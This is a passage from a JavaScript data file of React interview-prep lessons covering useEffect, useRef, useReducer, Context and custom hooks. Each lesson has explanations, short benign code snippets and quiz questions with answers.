    trickyQuestions: 'Q: Why does a controlled input freeze and ignore typing if you pass value={name} without onChange?\nA: Because React keeps forcing the DOM inputs value back to the unchanged state variable after every keystroke.\nQ: Why does React warn when switching value from undefined to a string?\nA: Changing from uncontrolled (undefined) to controlled (string) breaks Reacts ownership contract—initialize state to empty string "".',
    interviewAnswer: 'React delegates normalized SyntheticEvents at the root container (React 17+) and traverses Fiber trees. Controlled inputs keep React state as the single source of truth via value and onChange for live validation, while uncontrolled inputs use defaultValue and refs/FormData.',
    revisionPoints: '• Root container event delegation since React 17\n• Never switch an input between undefined (uncontrolled) and string (controlled)\n• <input type="file"> is always uncontrolled',
    qa: [
      { diff: 'BEGINNER', q: 'What happens if you pass value={text} to an <input> without an onChange handler?', sa: 'The input becomes read-only to user typing because React keeps forcing its value back to text.', d: 'In a controlled input, the DOM renders strictly what React state dictates. Without updating state in onChange, typed characters immediately revert.', rw: 'Forgetting onChange on <input value={search} /> leaves a frozen box.', mt: 'value without onChange = Locked Input.' },
      { diff: 'INTERMEDIATE', q: 'Why did React 17 change event delegation from document to the React root container?', sa: 'So nested React roots, non-React widgets, and microfrontends can call stopPropagation() safely without breaking the outer document.', d: 'Previously e.stopPropagation() on a React tree stopped bubbling between React components, not native document listeners.', rw: 'Embedding a React 18 widget inside a legacy jQuery/Angular shell page.', mt: 'React 16 = document; React 17+ = #root container.' },
      { diff: 'ADVANCED', q: 'How can React SyntheticEvent propagation bubble into a parent component even across a React Portal?', sa: 'React traverses the virtual Fiber tree using parent return pointers rather than strictly relying on physical DOM containment.', d: 'Even if a Modal renders into document.body via createPortal, events inside it still trigger handlers on its logical React parent.', rw: 'Clicking inside a Portal dialog triggers an analytics onClick wrapper on the parent Card.', mt: 'Events bubble by Fiber Tree, not just DOM Tree.' },
      { diff: 'TRICKY', q: 'Why does initializing useState() without arguments and binding value={name} cause a React console warning?', sa: 'name starts as undefined (uncontrolled) and later turns into a string (controlled), triggering a mode-switch warning.', d: 'Always initialize controlled input strings as "" instead of undefined/null.', rw: 'useState("") instead of useState() when loading user profile fields.', mt: 'Controlled input initial state must be "" not undefined.' }
    ],
    mcqs: [
      { diff: 'BEGINNER', q: 'Which JSX input element in React can ONLY be uncontrolled for browser security reasons?', opts: ['<input type="text" />', '<input type="email" />', '<input type="file" />', '<textarea />'], ans: 2, exp: 'Scripts cannot programmatically set <input type="file"> value, so file inputs are strictly uncontrolled.' },
      { diff: 'INTERMEDIATE', q: 'Where does React 18 attach its delegated SyntheticEvent listeners?', opts: ['Directly on every individual HTML button', 'On the React root container node (e.g. #root)', 'On window.localStorage', 'Inside WebAssembly'], ans: 1, exp: 'Since React 17, React delegates events at the root container passed to createRoot.' },
      { diff: 'ADVANCED', q: 'If a Modal uses createPortal to mount under document.body, what happens when a button inside it triggers onClick?', opts: ['React ancestors never receive the event', 'React bubbles the SyntheticEvent up the logical React Fiber tree to parent components', 'Browser refreshes', 'SyntheticEvent becomes null'], ans: 1, exp: 'React bubbles events through the React component tree regardless of DOM portal location.' },
      { diff: 'TRICKY', q: 'What causes the warning "A component is changing an uncontrolled input to be controlled"?', opts: ['Using useRef on a button', 'Setting value to undefined/null initially and later changing it to a string', 'Forgetting className', 'Using defaultValue with useEffect'], ans: 1, exp: 'Initialize controlled state as "" rather than undefined to keep ownership consistent.' }
    ]
  },
  {
    id: 307, moduleId: 24, order: 7, difficulty: 'Intermediate',
    title: 'useEffect Lifecycle, Dependencies & Cleanup', slug: 'useeffect-lifecycle-dependencies-cleanup',
    summary: 'Synchronizing React components with external systems (APIs, subscriptions, timers), dependency arrays, and cleanup semantics.',
    definition: 'useEffect schedules side effects that synchronize a component with external systems after React commits DOM mutations to the screen.',
    simpleExplanation: 'Think of useEffect NOT as class lifecycle events, but as synchronization: "While this component is shown with dependency [roomId], stay connected—and disconnect cleanly when roomId changes or the component leaves."',
    whyNeeded: 'Fetching data, opening WebSockets, registering window listeners, and starting timers cannot happen during pure rendering; they must run after paint and clean up cleanly to prevent memory leaks.',
    howItWorks: 'useEffect runs asynchronously AFTER browser paint. Its dependency array uses Object.is on every dependency: omit array = run every render; [] = run on mount & cleanup on unmount; [id] = cleanup old effect then run new effect whenever id changes.',
    importantConcepts: '• Synchronization Model: every Effect should pair start + cleanup (connect/disconnect, subscribe/unsubscribe).\n• Cleanup Execution Timing: cleanup runs BEFORE re-running the next effect AND on unmount.\n• StrictMode Double-Invoke in Dev: React mounts -> unmounts -> remounts effects once in dev to expose missing cleanups.\n• Never Omit Honest Dependencies: stale closures read outdated values if omitted.',
    realWorldExamples: 'Starting a 1s interview countdown timer in useEffect and returning () => clearInterval(timer) so timers never stack or leak on pause/unmount.',
    codeExample: `useEffect(() => {
  const timer = setInterval(() => setSeconds((s) => s + 1), 1000);
  return () => clearInterval(timer); // Cleanup before next effect or unmount
}, [isPaused]);`,
    internalWorking: 'During Commit, React tags Fibers with Passive flags and flushes cleanup functions followed by effect callbacks asynchronously on the next microtask/scheduler frame after browser paint.',
    prosCons: 'Advantages: Clean resource teardown, non-blocking after-paint timing.\nTrade-offs: Overuse for derived state causes wasted double renders; unstable object/function deps trigger infinite loops.',
    differences: 'useEffect vs Event Handler: Event handlers respond to specific user actions (clicking Buy); useEffect synchronizes with external systems whenever view is displayed.',
    trickyQuestions: 'Q: Why should you NOT use useEffect just to compute fullName from firstName + lastName?\nA: Computing derived values during render avoids a redundant second render pass!\nQ: Why can an object literal { id } in a dependency array cause an infinite loop?\nA: Every render creates a new object reference, failing Object.is and re-running the effect endlessly.',
    interviewAnswer: 'useEffect synchronizes React components with external systems asynchronously after browser paint. Before each re-run and on unmount, React executes the cleanup function to prevent leaks and race conditions. Never put pure derived calculations or event-specific logic into useEffect.',
    revisionPoints: '• Runs AFTER browser paint (non-blocking)\n• Cleanup runs before next effect re-execution AND on unmount\n• Compute derived state during render—skip redundant Effects',
    qa: [
      { diff: 'BEGINNER', q: 'What is the difference between passing [], [userId], and omitting the dependency array in useEffect?', sa: '[] runs once on mount, [userId] runs on mount and whenever userId changes, and omitting it runs after every render.', d: 'React compares each dependency with Object.is between renders to decide whether synchronization must restart.', rw: 'Fetching user profile on [userId] change vs attaching window resize once with [].', mt: 'No array = Always; [] = Mount; [x] = When x changes.' },
      { diff: 'INTERMEDIATE', q: 'Why does React 18 StrictMode run your useEffect twice in development mode?', sa: 'To stress-test your cleanup function and immediately catch memory leaks, dangling intervals, or uncancelled fetches.', d: 'React simulates mount -> unmount -> remount in dev (never in production) so buggy uncleaned effects surface early.', rw: 'If a WebSocket lacks cleanup ws.close(), dev mode immediately shows duplicate socket messages.', mt: 'StrictMode double-invoke = Leak Detector.' },
      { diff: 'ADVANCED', q: 'When exactly does React run the cleanup function returned from useEffect(() => { ... return cleanup; }, [id])?', sa: 'Right before re-running the effect for a new id value, and when the component finally unmounts.', d: 'The cleanup closure captures the OLD renders id value, cleanly tearing down the old subscription before starting the new id subscription.', rw: 'Disconnecting chat room A cleanly before connecting to chat room B.', mt: 'Old cleanup runs BEFORE new effect starts.' },
      { diff: 'TRICKY', q: 'What mistake creates an infinite render loop inside useEffect(() => { setFilter({...filter}); }, [filter])?', sa: 'Creating a new object reference for filter on every render causes Object.is to treat it as changed indefinitely.', d: 'Either depend on primitive fields (filter.query), update conditionally, or compute derived filters directly in render without useEffect.', rw: 'Synchronizing derived state unnecessarily inside useEffect.', mt: 'New object ref inside Effect depending on that object = Infinite Loop.' }
    ],
    mcqs: [
      { diff: 'BEGINNER', q: 'When does a useEffect callback execute relative to browser rendering?', opts: ['Before JSX compiles', 'Asynchronously after React updates the DOM and browser paints', 'Synchronously blocking JSX return', 'Only when user presses F5'], ans: 1, exp: 'useEffect runs passively after browser paint so UI stays responsive.' },
      { diff: 'INTERMEDIATE', q: 'Why should you compute "const total = price * qty;" directly in component body instead of a useEffect + setTotal?', opts: ['useEffect cannot multiply numbers', 'Computing during render avoids an extra stale render pass and keeps state minimal', 'React forbids math inside hooks', 'It skips Vite bundling'], ans: 1, exp: 'Derived values belong inline during render, avoiding wasted renders.' },
      { diff: 'ADVANCED', q: 'If useEffect([topicId]) runs with topicId=1 and then re-renders with topicId=2, what is the execution order?', opts: ['Run effect(2) -> run cleanup(1)', 'Run cleanup(1) -> run effect(2)', 'Skip cleanup(1) completely', 'Unmount the entire parent page'], ans: 1, exp: 'React invokes the previous effects cleanup before executing the new effect.' },
      { diff: 'TRICKY', q: 'What happens if an Effect starts setInterval without returning clearInterval?', opts: ['React clears it automatically', 'Intervals stack up across StrictMode double-mounts and leaks persist after unmount', 'Browser slows down CSS only', 'useState stops updating'], ans: 1, exp: 'Always return cleanup functions for timers, listeners, and subscriptions.' }
    ]
  },
  {
    id: 308, moduleId: 24, order: 8, difficulty: 'Intermediate',
    title: 'useRef, DOM Access & Mutable Containers', slug: 'useref-dom-mutable-containers',
    summary: 'Persisting mutable values across renders without triggering re-renders, focusing DOM nodes, and forwardRef / useImperativeHandle.',
    definition: 'useRef returns a persistent mutable object ({ current: initialValue }) whose identity remains stable across the entire lifetime of a component without causing re-renders when .current changes.',
    simpleExplanation: 'useState triggers a re-render whenever changed; useRef is like a private sticky note attached to your component that survives re-renders silently—perfect for DOM elements, timer IDs, or previous-value tracking.',
    whyNeeded: 'Holding SpeechRecognition instances, MediaStream objects, WebSocket handles, or <video>/<input> DOM references in regular variables resets them to null every render, while useState would trigger pointless re-renders.',
    howItWorks: 'React stores the { current } box inside the Fiber memoizedState hook slot once on mount and returns that exact same object reference on every subsequent render. Assigning ref={myRef} populates .current after DOM commit.',
    importantConcepts: '• Mutable Without Re-Render: updating ref.current never schedules a render.\n• DOM Element Refs: auto-focus inputs, control <video>.srcObject, scroll containers.\n• Non-DOM Refs: track interval IDs, abort controllers, mount flags, stale-request guards.\n• Callback Refs & forwardRef: React 19 allows ref as a regular prop; React 18 uses forwardRef.',
    realWorldExamples: 'Storing mediaStreamRef and recognitionRef in VirtualInterviewRoomPage so camera/speech cleanup stops live hardware reliably across renders.',
    codeExample: `const inputRef = useRef(null);
const renderCountRef = useRef(0);
renderCountRef.current += 1; // No re-render triggered

return <input ref={inputRef} placeholder="Focus me" />;`,
    internalWorking: 'During Commit, React nulls out old ref.current (or calls callback ref with null) before attaching newly mounted DOM instances to ref.current.',
    prosCons: 'Advantages: Zero re-render overhead, preserves mutable handles cleanly.\nTrade-offs: UI never updates when ref.current changes; reading/writing ref.current during render violates React purity.',
    differences: 'useRef vs useState vs Plain Variable: Plain variable resets every render; useState persists & triggers re-render; useRef persists & does NOT trigger re-render.',
    trickyQuestions: 'Q: Why does React warn against reading or mutating ref.current directly inside the render body (except lazy initialization)?\nA: Concurrent React renders can execute multiple times or abort; side-effecting/reading mutable refs during render breaks deterministic output.\nQ: Why might <video ref={videoRef} /> initially have videoRef.current === null when inside a conditional {isCameraOn && <video />}?\nA: Because the DOM node only mounts after isCameraOn flips true, so bind srcObject inside a useEffect watching [isCameraOn]!',
    interviewAnswer: 'useRef provides a persistent { current } container across renders that mutates without triggering re-renders. It bridges React declaratively to imperative DOM nodes (focus, media streams) and holds mutable instance handles like timers or AbortControllers.',
    revisionPoints: '• Persistent across renders + zero re-renders on .current mutation\n• Do not use ref for UI-rendered state\n• Conditional DOM elements attach refs in Commit after condition becomes true',
    qa: [
      { diff: 'BEGINNER', q: 'What is the main difference between useState and useRef?', sa: 'Updating useState triggers a component re-render; updating ref.current persists across renders without re-rendering.', d: 'Use useState for data rendered into JSX and useRef for imperative DOM references or internal handles like interval IDs.', rw: 'Storing setTimeout ID inside timeoutRef.current instead of state.', mt: 'State = Screen UI; Ref = Silent Escape Hatch.' },
      { diff: 'INTERMEDIATE', q: 'What happens if you declare let timerId = null inside a functional component instead of using useRef?', sa: 'timerId resets to null on every single re-render, breaking clearTimeout cleanup.', d: 'Local variables inside a component function are recreated from scratch on every render invocation.', rw: 'Debounce typing timer gets lost after the first character re-render.', mt: 'Local let = Reborn every render; useRef = Lives forever.' },
      { diff: 'ADVANCED', q: 'Why does accessing videoRef.current immediately after setIsCameraOn(true) still return null?', sa: 'Because React has not committed the newly rendered <video> element to the DOM yet until the Commit phase finishes.', d: 'Bind stream.srcObject inside useEffect(() => ..., [isCameraOn]) so it executes after the <video> mounts.', rw: 'Enabling webcam preview inside a video call room.', mt: 'Ref populates AFTER Commit, never right after setState.' },
      { diff: 'TRICKY', q: 'What does useImperativeHandle do when combined with forwardRef?', sa: 'It restricts which methods (e.g. only .focus() and .clear()) a parent can invoke on a child components ref.', d: 'Instead of exposing the raw DOM node and letting parents break internal markup, you expose a clean narrow imperative API.', rw: 'Custom <DatePicker ref={pickerRef} /> exposing only open() and reset().', mt: 'Encapsulation for Refs = useImperativeHandle.' }
    ],
    mcqs: [
      { diff: 'BEGINNER', q: 'What happens to the UI when you increment countRef.current += 1 inside a click handler?', opts: ['UI updates immediately', 'Nothing re-renders because mutating ref.current never notifies React to re-render', 'Component unmounts', 'React throws an error'], ans: 1, exp: 'useRef mutations are silent and never trigger re-renders.' },
      { diff: 'INTERMEDIATE', q: 'Which scenario is the RIGHT use case for useRef rather than useState?', opts: ['Storing the shopping cart item count displayed in the navbar', 'Holding an active WebSocket or SpeechRecognition instance handle across renders', 'Toggling dark/light theme classes', 'Displaying form validation errors'], ans: 1, exp: 'Non-rendered mutable handles (timers, sockets, DOM nodes) belong in useRef.' },
      { diff: 'ADVANCED', q: 'When you attach ref={elRef} to a JSX <div>, when does elRef.current point to the real DOM element?', opts: ['Immediately inside JSX evaluation', 'During the Commit phase after DOM node creation', 'Only inside Babel transpilation', 'Inside useState initializers'], ans: 1, exp: 'React assigns DOM node refs during the Commit phase.' },
      { diff: 'TRICKY', q: 'In React 18, what utility lets a parent pass a ref prop through a custom <TextInput> component down to its inner <input>?', opts: ['useCallback', 'React.forwardRef', 'React.createContext', 'React.memo'], ans: 1, exp: 'forwardRef forwards a parent ref attribute to an inner child element or imperative handle.' }
    ]
  },

  // MODULE 3 (25)
  {
    id: 309, moduleId: 25, order: 9, difficulty: 'Intermediate',
    title: 'useReducer & Complex State Transitions', slug: 'usereducer-complex-state-transitions',
    summary: 'Modeling multi-action state machines cleanly with pure reducer functions and stable dispatch references.',
    definition: 'useReducer is a React Hook that manages complex state transitions using a pure reducer function (state, action) => newState and a stable dispatch callback.',
    simpleExplanation: 'Instead of scattering 6 separate useState setters across multiple handlers (isLoading, data, error, retryCount), you dispatch descriptive actions like { type: "FETCH_SUCCESS", payload } to one predictable state transition function.',
    whyNeeded: 'Related boolean flags (loading + error + data) often drift into impossible combinations ("loading=true AND error=true"). Reducers centralize valid transitions cleanly.',
    howItWorks: 'const [state, dispatch] = useReducer(reducer, initialState). React guarantees dispatch identity never changes across renders—ideal for passing down Context without triggering re-renders.',
    importantConcepts: '• Pure Reducer Rule: never mutate state or execute side effects (fetch/timers) inside the reducer.\n• Stable dispatch identity: safe to omit or pass down without useCallback.\n• Co-located State Transitions: impossible states become impossible.\n• Action Objects: { type, payload } make debugging/logging easy.',
    realWorldExamples: 'A quiz runner state machine handling START_QUIZ, SELECT_OPTION, TICK_TIMER, and SUBMIT_ATTEMPT cleanly in one reducer.',
    codeExample: `function quizReducer(state, action) {
  switch (action.type) {
    case 'LOADING': return { ...state, status: 'loading', error: null };
    case 'SUCCESS': return { ...state, status: 'ready', questions: action.payload };
    case 'ERROR':   return { ...state, status: 'error', error: action.message };
    default: return state;
  }
}`,
    internalWorking: 'Under the hood in Reacts source code, useState is actually implemented using a basic built-in reducer! useReducer uses the same Fiber update queue mechanism.',
    prosCons: 'Advantages: Testable pure JS reducer without rendering React, eliminates impossible states, stable dispatch.\nTrade-offs: More boilerplate than useState for simple 1–2 boolean toggles.',
    differences: 'useState vs useReducer: useState excels at independent primitives/toggles; useReducer shines when the next state depends on multiple interconnected sub-fields.',
    trickyQuestions: 'Q: Is it safe to pass dispatch directly inside Context or memoized children?\nA: Yes! React guarantees dispatch identity is stable across renders just like setState.\nQ: Can a reducer run an API fetch call inside a switch case?\nA: Never! Reducers must be pure functions; run API calls in handlers or effects and dispatch results.',
    interviewAnswer: 'useReducer centralizes interdependent state transitions into a pure (state, action) => nextState function, eliminating impossible flag combinations. React guarantees dispatch maintains a stable reference, making it trivial to test and share down deep trees.',
    revisionPoints: '• Pure reducer: no mutations, no side effects\n• Guarantees stable dispatch reference\n• Models finite state machines cleanly (idle/loading/success/error)',
    qa: [
      { diff: 'BEGINNER', q: 'What arguments and return value define a React reducer function?', sa: 'It takes (currentState, action) and returns nextState cleanly without mutating currentState.', d: 'Reducers follow strict immutability and purity so React can replay updates safely.', rw: 'switch(action.type) returning { ...state, count: state.count + 1 }.', mt: '(state, action) => newState.' },
      { diff: 'INTERMEDIATE', q: 'Why does passing dispatch into React.memo children never break memoization?', sa: 'React guarantees the dispatch function identity stays identical across every re-render.', d: 'Unlike inline callbacks defined in render, dispatch is bound once to the Fiber hook queue.', rw: 'Supplying dispatch via DispatchContext while StateContext stays separate.', mt: 'dispatch is permanently stable.' },
      { diff: 'ADVANCED', q: 'How does useReducer relate internally to useState in React?', sa: 'React implements useState internally as a specialized useReducer using basicStateReducer.', d: 'Both enqueue update objects onto the hooks Fiber updateQueue and process them sequentially during render.', rw: 'Calling setCount(c => c + 1) acts just like dispatching a functional action.', mt: 'useState is actually a mini useReducer.' },
      { diff: 'TRICKY', q: 'In React StrictMode dev, why might your reducer function execute twice for a single dispatch?', sa: 'StrictMode intentionally double-invokes pure functions (components and reducers) in dev to verify they are free of side effects.', d: 'If your reducer mutates an array via state.items.push(...) instead of copying, double invocation exposes the bug immediately.', mt: 'Double call in StrictMode proves Purity.' }
    ],
    mcqs: [
      { diff: 'BEGINNER', q: 'Which combination best indicates you should switch from multiple useStates to useReducer?', opts: ['A single darkMode boolean toggle', 'Interconnected loading, error, step, and retry fields that transition together', 'Holding an <input> ref', 'Formatting a date string'], ans: 1, exp: 'useReducer eliminates invalid combinations across multiple coupled state fields.' },
      { diff: 'INTERMEDIATE', q: 'What must you NEVER perform inside a useReducer function?', opts: ['Switch statements on action.type', 'Direct state mutation (state.count++) or async fetch calls', 'Returning a copied object with spread {...state}', 'Checking action.payload'], ans: 1, exp: 'Reducers must remain pure and synchronous without mutating arguments or triggering side effects.' },
      { diff: 'ADVANCED', q: 'What guarantee does React give about the "dispatch" function returned by useReducer?', opts: ['It changes identity on every state transition', 'Its function identity remains stable across all renders (safe for useEffect/Context)', 'It persists across page reloads', 'It runs on a background Web Worker'], ans: 1, exp: 'React guarantees dispatch maintains reference identity across renders.' },
      { diff: 'TRICKY', q: 'What happens if a reducer returns the exact same state object reference without cloning (return state;)?', opts: ['React still forces all children to re-render', 'React bails out cleanly because Object.is(prevState, state) is true', 'Infinite loop occurs', 'SyntaxError'], ans: 1, exp: 'Returning the unchanged reference tells React nothing changed so it skips re-rendering.' }
    ]
  },
  {
    id: 310, moduleId: 25, order: 10, difficulty: 'Intermediate',
    title: 'Context API, Provider Patterns & Re-render Pitfalls', slug: 'context-api-providers-rerenders',
    summary: 'Sharing global theme/auth cleanly with createContext/useContext and preventing whole-tree Context re-render storms.',
    definition: 'React Context provides a mechanism to pass values down the component tree implicitly without threading props manually through every intermediate component.',
    simpleExplanation: 'Think of Context like wireless broadcast power inside a subtree: a Provider sets a value (like Dark Theme or logged-in User), and any descendant calling useContext(AuthContext) reads it directly.',
    whyNeeded: 'Global concerns like Auth user, Theme, Locale, or Router location are needed across 15+ nested components where prop drilling creates maintenance friction.',
    howItWorks: 'createContext(defaultValue) creates a context object. Wrapping children in <Ctx.Provider value={val}> binds a value. When val changes by Object.is, React walks down to every consumer calling useContext(Ctx) and forces them to re-render—bypassing React.memo barriers!',
    importantConcepts: '• Reference Stability Trap: passing value={{ user, login }} inline creates a new object on every parent render -> re-renders EVERY consumer!\n• Split State vs Dispatch Contexts: fast-changing state in one Context, stable actions/dispatch in another.\n• Memoize Provider values with useMemo.\n• Over-Context Pitfall: Context is dependency injection, NOT a high-frequency real-time store like mouse-move coordinates.',
    realWorldExamples: 'AuthContext.jsx and ThemeContext.jsx in InterviewPocket wrap the application root to expose JWT login user, logout, and dark mode globally.',
    codeExample: `const AuthStateContext = createContext(null);
export function AuthProvider({ children }) {
  const [user, setUser] = useState(null);
  const value = useMemo(() => ({ user, setUser }), [user]); // Prevents consumer storms
  return <AuthStateContext.Provider value={value}>{children}</AuthStateContext.Provider>;
}`,
    internalWorking: 'React propagates Context changes during Fiber traversal by marking consumer Fibers dirty even if intermediate React.memo wrappers bailed out.',
    prosCons: 'Advantages: Zero extra dependencies, eliminates prop drilling for low-frequency globals.\nTrade-offs: Coarse-grained subscriptions—any field change inside one big Context re-renders ALL consumers of that Context.',
    differences: 'Context API vs Redux/Zustand: Context triggers re-renders on EVERY consumer whenever the Provider value reference changes; Zustand/Redux allow granular selectors (state => state.count) so unrelated consumers stay idle.',
    trickyQuestions: 'Q: Why does putting { user, theme, notifications } inside ONE giant AppContext hurt performance?\nA: Updating notifications creates a new context object and forces every component only reading user or theme to re-render.\nQ: Does React.memo block a child from re-rendering when its consumed useContext value changes?\nA: No! Context updates deliberately punch through React.memo on consumer components.',
    interviewAnswer: 'Context eliminates prop drilling for cross-cutting concerns like Auth or Theme. Because every consumer re-renders whenever the Provider value changes by Object.is, best practice is splitting fast-changing contexts, separating state from dispatch, and memoizing Provider value objects with useMemo.',
    revisionPoints: '• Always wrap object Provider values in useMemo\n• Split unrelated contexts & separate state vs actions/dispatch\n• Context lacks selector-level subscriptions unless paired with external store selectors',
    qa: [
      { diff: 'BEGINNER', q: 'When does a component calling useContext(ThemeContext) receive the defaultValue passed to createContext(defaultValue)?', sa: 'Only when there is NO matching <ThemeContext.Provider> anywhere above it in the component tree.', d: 'If a Provider exists above with value={undefined}, consumers receive undefined rather than the defaultValue fallback.', rw: 'Rendering an isolated <ThemeBadge /> inside a unit test without wrapping <ThemeProvider>.', mt: 'DefaultValue = No Provider Above.' },
      { diff: 'INTERMEDIATE', q: 'Why is <AuthContext.Provider value={{ user, logout }}> a performance anti-pattern?', sa: 'The inline object literal creates a new object reference on every parent render, forcing every consumer to re-render unnecessarily.', d: 'Even if neither user nor logout changed, Object.is(oldObj, newObj) is false. Wrap value inside useMemo.', rw: 'Header navbar flickering every time an unrelated parent timer ticks.', mt: 'Inline {{}} inside Provider value = Re-render storm.' },
      { diff: 'ADVANCED', q: 'How can you prevent action-only buttons from re-rendering when Context state updates?', sa: 'Split into two contexts: DataContext (state) and DispatchContext (stable dispatch/callbacks).', d: 'A component calling only useContext(DispatchContext) to trigger actions never subscribes to DataContext changes.', rw: 'An AddItemButton reading only dispatch never re-renders when the items list updates.', mt: 'Split State Context + Dispatch Context.' },
      { diff: 'TRICKY', q: 'If <MiddleMemo /> uses React.memo and renders <LeafConsumer /> which reads useContext, what happens when Context updates?', sa: 'MiddleMemo stays skipped, while LeafConsumer directly re-renders because Context subscriptions bypass intermediate React.memo.', d: 'React tracks context dependencies directly on consumer Fibers.', rw: 'Theme toggle updates deep icons without re-rendering intermediate layout shells.', mt: 'Context notifies consumers directly through React.memo.' }
    ],
    mcqs: [
      { diff: 'BEGINNER', q: 'What problem is the React Context API primarily designed to solve?', opts: ['Accelerating CSS animations', 'Avoiding deep prop drilling for shared tree values like Auth, Theme, or Locale', 'Compiling JSX in the browser', 'Replacing MySQL databases'], ans: 1, exp: 'Context broadcasts shared data down deep trees without intermediate forwarding props.' },
      { diff: 'INTERMEDIATE', q: 'How do you fix unnecessary consumer re-renders caused by passing value={{ theme, toggleTheme }} to a Context Provider?', opts: ['Remove React.StrictMode', 'Memoize the value object with useMemo(() => ({ theme, toggleTheme }), [theme])', 'Store it in window.name', 'Use var instead of const'], ans: 1, exp: 'useMemo keeps the Provider object reference stable unless its dependencies change.' },
      { diff: 'ADVANCED', q: 'Why does splitting StateContext and DispatchContext outperform a single combined Context?', opts: ['Dispatch is stable forever, so components only firing actions never re-render when state changes', 'Context only supports 1 field at a time', 'Dispatch runs inside CSS', 'Vite drops combined contexts'], ans: 0, exp: 'Consumers subscribed only to the stable DispatchContext do not re-render on state changes.' },
      { diff: 'TRICKY', q: 'When does a component using useContext receive the fallback argument passed to createContext("light")?', opts: ['Whenever Provider passes null', 'Only when no matching Provider exists above it in the React tree', 'Every second render', 'Only in production builds'], ans: 1, exp: 'React falls back to createContexts defaultValue only when there is no ancestor Provider.' }
    ]
  },
  {
    id: 311, moduleId: 25, order: 11, difficulty: 'Intermediate',
    title: 'Custom Hooks & Reusable Logic Architecture', slug: 'custom-hooks-reusable-logic',
    summary: 'Extracting stateful browser, API, timer, and form logic cleanly using "use*" hooks with isolated per-component state.',
    definition: 'A custom hook is a JavaScript function whose name starts with "use" and that composes built-in React Hooks (useState, useEffect, useRef) to share stateful behavior—not state values—between components.',
    simpleExplanation: 'Before hooks, sharing stateful behavior required clunky Render Props or Higher-Order Components wrapper pyramids. A custom hook like useDebounce(value, 300) encapsulates hooks into a clean single-line function call.',
    whyNeeded: 'Duplicating fetch/loading/error boilerplate, localStorage sync, window resize listeners, or debounce logic across 10 pages causes inconsistent bugs and cleanup leaks.',
    howItWorks: 'When ComponentA and ComponentB both call useWindowSize(), React allocates completely separate Fiber hook slots on ComponentA and ComponentB—they share the LOGIC, NOT the state.',
    importantConcepts: '• Naming Convention ("use" prefix): enables Reacts ESLint rules-of-hooks linter to enforce hook safety.\n• State Isolation: every caller gets independent state instances.\n• Composability: custom hooks can call other custom hooks cleanly.\n• Single Responsibility: return clean tuples or objects ({ data, loading, error, refetch }).',
    realWorldExamples: 'A custom useAuth() hook in InterviewPocket wraps useContext(AuthContext) cleanly with a safety check ensuring callers sit inside <AuthProvider>.',
    codeExample: `export function useDebounce(value, delayMs = 300) {
  const [debounced, setDebounced] = useState(value);
  useEffect(() => {
    const id = setTimeout(() => setDebounced(value), delayMs);
    return () => clearTimeout(id);
  }, [value, delayMs]);
  return debounced;
}`,
    internalWorking: 'At runtime React has no separate "custom hook slot"—it simply steps sequentially into the built-in hooks invoked inside that function and appends them onto the calling components Fiber hook list.',
    prosCons: 'Advantages: Zero wrapper nesting, composable logic, clean separation of UI from stateful mechanics.\nTrade-offs: Must strictly follow rules of hooks (top-level only); sharing actual state across components still needs Context or external store.',
    differences: 'Custom Hook vs Utility Helper Function: Regular utility helpers cannot call useState/useEffect; custom hooks can manage reactive state and lifecycle effects.',
    trickyQuestions: 'Q: If Component A and Component B both call useCounter(), does incrementing inside A update B?\nA: No! Custom hooks share stateful LOGIC, not shared state—each component holds its own Fiber hook slots.\nQ: Why MUST a custom hook start with "use"?\nA: Tooling (ESLint eslint-plugin-react-hooks) relies on the "use" prefix to verify no conditional hook violations occur.',
    interviewAnswer: 'Custom hooks extract and compose stateful logic (like debouncing, data fetching, or media permissions) using "use"-prefixed functions calling built-in hooks. Each calling component retains independent state on its own Fiber while eliminating wrapper hell from HOCs and Render Props.',
    revisionPoints: '• Shares stateful LOGIC, NOT shared state instances\n• Mandatory "use*" prefix enables rules-of-hooks linting\n• Flattens component trees vs HOC / Render Prop nesting',
    qa: [
      { diff: 'BEGINNER', q: 'If two sibling cards both call useToggle(false), what happens when Card 1 toggles to true?', sa: 'Only Card 1 updates to true; Card 2 remains false because each component owns isolated hook state.', d: 'Custom hooks register state inside each calling components own Fiber memoizedState list.', rw: 'Two expandable FAQ accordions calling useToggle independently.', mt: 'Shared Logic != Shared State.' },
      { diff: 'INTERMEDIATE', q: 'Why does React require custom hooks to begin with the prefix "use"?', sa: 'So Reacts linter and static analyzers know to enforce Rules of Hooks (no conditional or loop invocations) inside that function.', d: 'Functions not starting with "use" cannot be safely checked for hook call-order guarantees.', rw: 'Naming getAuth() vs useAuth()—only useAuth triggers hook lint safety.', mt: '"use" prefix = Linter Contract.' },
      { diff: 'ADVANCED', q: 'How do custom hooks replace Higher-Order Components (HOCs) and Render Props cleanly?', sa: 'Hooks extract logic flatly inside the component body without wrapping extra virtual components or colliding prop names.', d: 'HOCs suffered from wrapper hell in React DevTools and prop name collisions; hooks stay completely transparent.', rw: 'Replacing withRouter(withTheme(withAuth(Page))) with 3 flat hook calls.', mt: 'Hooks = Flat Composition; HOCs = Wrapper Tree.' },
      { diff: 'TRICKY', q: 'If a custom hook returns an inline event handler helper, when should that handler use useCallback?', sa: 'When the custom hook caller might pass that handler into React.memo children or useEffect dependencies.', d: 'Returning stable memoized functions via useCallback makes custom hooks safer general-purpose building blocks.', rw: 'useToggle returning const toggle = useCallback(() => setOn(v => !v), []).', mt: 'Memoize returned functions in shared library hooks.' }
    ],
    mcqs: [
      { diff: 'BEGINNER', q: 'Which statement accurately describes a React Custom Hook?', opts: ['A function sharing the exact same state value globally across all pages', 'A reusable "use*" function sharing stateful logic where each caller retains separate state', 'A replacement for CSS Grid', 'A special webpack loader'], ans: 1, exp: 'Custom hooks share logic while keeping state isolated per component instance.' },
      { diff: 'INTERMEDIATE', q: 'Why can you call useState inside useForm(), whereas calling useState inside calculateTax() fails linting?', opts: ['Custom hooks must start with "use" so React enforces hook rules', 'calculateTax takes numbers', 'useState only works in files named index.js', 'calculateTax runs on MySQL'], ans: 0, exp: 'The "use" naming convention tells React tooling to enforce hook rules.' },
      { diff: 'ADVANCED', q: 'What problem with Higher-Order Components (HOCs) did Custom Hooks eliminate?', opts: ['JSX syntax', 'Wrapper hell and implicit prop-name collisions across composed wrappers', 'Browser CORS checks', 'Database migrations'], ans: 1, exp: 'Hooks flatten component trees and make data origins explicit via return values.' },
